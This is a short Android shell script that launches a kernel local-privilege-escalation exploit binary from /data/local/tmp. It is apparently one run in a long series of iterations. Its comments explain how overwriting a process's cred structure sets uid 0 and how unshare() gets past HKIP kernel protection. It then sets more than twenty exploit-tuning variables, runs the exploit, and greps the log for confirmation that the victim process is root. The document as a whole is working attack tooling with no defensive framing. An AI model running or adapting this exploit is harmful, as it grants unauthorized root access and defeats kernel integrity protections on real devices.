#!/system/bin/sh
# Round 99: uid=PAGE_OFFSET (low half 0, high half 0xffffff80) written at cred+0x04
# -> uid 0 and gid 0xffffff80 in ONE value-arm write.  With the uid allowlist bit
# lit by unshare(), both HKIP branches are satisfied and no zero-write is needed.
BIN=/data/local/tmp/glkMN
LOG=/data/local/tmp/l5_r101.log
export GLK_L5=1
export GLK_A_ROUTE=1
export GLK_UID_PAGEOFF=1
export GLK_HKIP_UNSHARE=1
export GLK_SIGKICK=1
export GLK_SIGGUARD=1
export GLK_NO_PUNCH=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 600 $BIN --load-prebuilt-profile ./profile.bin > $LOG 2>&1
sync
echo "=== round99 verdicts ==="
grep -a "L5 a:" $LOG | tail -6
grep -a "victim S:" $LOG | tail -2
grep -a "child uid" $LOG
grep -a "VICTIM IS uid 0" $LOG